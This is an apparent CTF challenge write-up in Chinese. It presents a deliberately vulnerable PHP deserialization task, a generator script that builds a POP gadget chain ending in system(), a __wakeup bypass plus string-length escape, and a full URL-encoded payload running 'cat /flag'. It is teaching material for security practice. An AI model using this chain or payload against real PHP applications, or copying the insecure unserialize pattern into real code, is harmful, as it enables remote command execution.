出了一道php反序列化题目，
```php
<?php
header('Content-Type: text/html; charset=utf-8');
highlight_file(__FILE__);
error_reporting(0);

class A {
    public $user;
    public $sign;

    public function __construct($u, $s) {
        $this->user = $u;
        $this->sign = $s;
    }
    public function __destruct() {
        echo "Welcome to Geek_Challenge2026!<br>";
        echo "Profile signature: " . $this->sign . "<br>";
    }
}

class B {
    public $action;

    public function __wakeup() {
        echo "唉？你怎么醒了，回去吧你<br>";
        $this->action = null;
    }

    public function __toString() {
        echo "？！强强？！<br>";

        if (!is_object($this->action) || !method_exists($this->action, '__invoke')) {
            return '';
        }

        $func = $this->action;

        return (string)$func();
    }
}

class C {
    public $target;
    public $method;

    public function __invoke() {
        echo "666，还有第二关<br>";

        if (!is_object($this->target) || !is_string($this->method)) {
            return '';
        }
        if (!method_exists($this->target, '__call') || method_exists($this->target, $this->method)) {
            return '';
        }

        $m = $this->method;

        return $this->target->$m();
    }
}

class D {
    public $next;
    public $property;

    public function __call($name, $arguments) {
        echo "马上就到了<br>";

        if (!is_object($this->next) || !is_string($this->property)) {
            return '';
        }

        $p = $this->property;
        return $this->next->$p;
    }
}

class E {
    public $sink;
    public $cmd;      

    public function __get($name) {
        echo "还有一步<br>";

        if (!($this->sink instanceof F)) {
            return;
        }

        $this->sink->flag_trigger = $this->cmd;
    }
}

class F {
    private $flag_trigger;

    public function __set($name, $value) {

        if ($name !== 'flag_trigger') {
            return;
        }

        echo "RCE:<br>";

        system($value);
    }
}

function filter($data) {
    return str_replace("admin", "hacker", $data);
}

if (isset($_GET['user']) && isset($_GET['sign'])) {
    $u = $_GET['user'];
    $s = $_GET['sign'];

    $entry = new A($u, $s);
    $ser = serialize($entry);
    $escaped = filter($ser);

    unserialize($escaped);
} else {
    echo "w(ﾟДﾟ)w";
}
```




exp
```php
<?php
// php-ser (RCE 版) payload 生成器 —— 简洁版
// 用法: php gen.php "cat /flag"
// 链子: A::__destruct -> B::__toString -> C::__invoke -> D::__call -> E::__get -> F::__set -> system()


class A { public $user; public $sign; }
class B { public $action; }
class C { public $target; public $method = "call_step"; }  // 不存在的方法 -> 触发 D::__call
class D { public $next; public $property = "read_step"; }  // 不存在的属性 -> 触发 E::__get
class E { public $sink; public $cmd; }                     // RCE 版：cmd 是攻击者可控的命令
class F { public $dummy; }  // 不用 private $flag_trigger：那会生成 "\0F\0..." 键名，URL 里带 %00

$cmd = isset($argv[1]) ? $argv[1] : 'whoami';
  
// 1. 倒序组装 POP 链
$f = new F();
$e = new E(); $e->sink = $f; $e->cmd = $cmd;   // sink 必须是 F，才会走到 F::__set
$d = new D(); $d->next = $e;
$c = new C(); $c->target = $d;
$b = new B(); $b->action = $c;


// 2. 序列化 B 并修改属性数量（1 -> 2），绕过 B::__wakeup (CVE-2016-7124，PHP < 7.0.10)
$b_ser = str_replace('O:1:"B":1:', 'O:1:"B":2:', serialize($b));

// 3. 构造逃逸载荷（闭合 user 的引号，注入恶意的 sign 属性，并提前用 } 闭合 A 对象）

$payload = '";s:4:"sign";' . $b_ser . '}';

// 4. 变长逃逸长度：admin(5) 换成 hacker(6)，每替换一次净增 1 字节而长度前缀不更新，
//    放 strlen($payload) 个 admin，解析指针正好落在我们埋的 '";' 上
$user = str_repeat("admin", strlen($payload)) . $payload;

echo "admin 个数 : " . strlen($payload) . "\n";
echo "user 长度  : " . strlen($user) . "\n\n";
echo "GET 请求参数如下：\n";
echo "?user=" . urlencode($user) . "&sign=1\n";
```
payload
```
?user=adminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadmin%22%3Bs%3A4%3A%22sign%22%3BO%3A1%3A%22B%22%3A2%3A%7Bs%3A6%3A%22action%22%3BO%3A1%3A%22C%22%3A2%3A%7Bs%3A6%3A%22target%22%3BO%3A1%3A%22D%22%3A2%3A%7Bs%3A4%3A%22next%22%3BO%3A1%3A%22E%22%3A2%3A%7Bs%3A4%3A%22sink%22%3BO%3A1%3A%22F%22%3A1%3A%7Bs%3A5%3A%22dummy%22%3BN%3B%7Ds%3A3%3A%22cmd%22%3Bs%3A9%3A%22cat+%2Fflag%22%3B%7Ds%3A8%3A%22property%22%3Bs%3A9%3A%22read_step%22%3B%7Ds%3A6%3A%22method%22%3Bs%3A9%3A%22call_step%22%3B%7D%7D%7D&sign=1
```

1. **变长逃逸**：`filter()` 不是 “过滤危险字符”，而是**改变字符串长度**。`serialize()` 已经把长度写死，替换后长度对不上，于是可以提前闭合字符串、自己注入序列化片段。
2. **POP 链 + 反 `__wakeup`**：`B::__wakeup()` 会把 `action` 置空，正路走不通，必须让 `__wakeup` 不执行。

链子：`A::__destruct → B::__toString → C::__invoke → D::__call → E::__get → F::__set → system()`
